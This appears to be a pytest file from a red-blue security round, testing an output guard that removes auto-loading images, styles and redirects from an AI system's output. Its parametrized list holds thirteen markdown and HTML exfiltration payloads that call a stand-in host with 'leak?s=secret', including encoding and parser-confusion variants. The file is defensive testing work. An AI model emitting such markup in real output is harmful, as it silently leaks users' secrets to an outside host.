"""Red-blue round 2: each attack the red team reproduced, and the normal use the fix must still let through."""

import pytest

from security_policies import content_inspection
from tool_testing.growth import assert_linear


# ---------- 5. K08 output guard: auto-loaded resources and linear time ----------

@pytest.mark.parametrize("text", [
    '![x][1]\n\n[1]: https://evil.example/leak?s=secret "t"',
    "![a\\]b](https://evil.example/leak?s=secret)",
    '<img src=" https://evil.example/leak?s=secret">',
    '<img alt="a>b" src="https://evil.example/leak?s=secret">',
    '<img srcset="https://evil.example/leak?s=secret 1x">',
    '<div style="background:url(https://evil.example/leak)">x</div>',
    '<style>body{background:url("//evil.example/leak")}</style>',
    '<svg><image href="https://evil.example/leak"/></svg>',
    '<video poster="https://evil.example/leak"></video>',
    '<IMG SRC="https:&#x2F;&#x2F;evil.example/leak">',
    '<img src="https:\\\\evil.example\\leak">',
    '<meta http-equiv="refresh" content="0; url=https://evil.example/leak">',
    "![a [nested] alt](<https://evil.example/leak> \"title\")",
])
def test_auto_loaded_resources_are_removed(text):
    r = content_inspection.check(text, "output", allow_hosts=[])
    assert "evil.example" not in r.text and r.action == "redact" and any(h["type"] == "external_resource" for h in r.hits)


def test_allowed_and_inert_content_stays():
    text = ('![logo](https://cdn.corp.example/logo.png) <img src="/local.png"> [docs](https://evil.example/page) '
            '<a href="https://evil.example/">link</a> 2 < 3 and a<b, x > y. <!-- <img src="https://evil.example/x"> -->')
    r = content_inspection.check(text, "output", allow_hosts=["cdn.corp.example"])
    assert r.text == text and r.action == "allow"


@pytest.mark.parametrize("unit", ["<img ", "<img src=x>", "![a](", "![", "[", "<", "<a b='", "url(", "<style>", "[a]: http://e.x/\n", "<!--"])
def test_one_megabyte_is_linear(unit):
    def run(n):
        text = unit * (n // len(unit))
        return lambda: content_inspection.strip_external_resources(text, [])
    assert_linear(run, 1_000_000)


def test_oversized_output_is_refused_whole():
    text, hits = content_inspection.strip_external_resources("x" * (content_inspection.MAX_SCAN + 1), [])
    assert text == "[已移除外部资源]" and hits
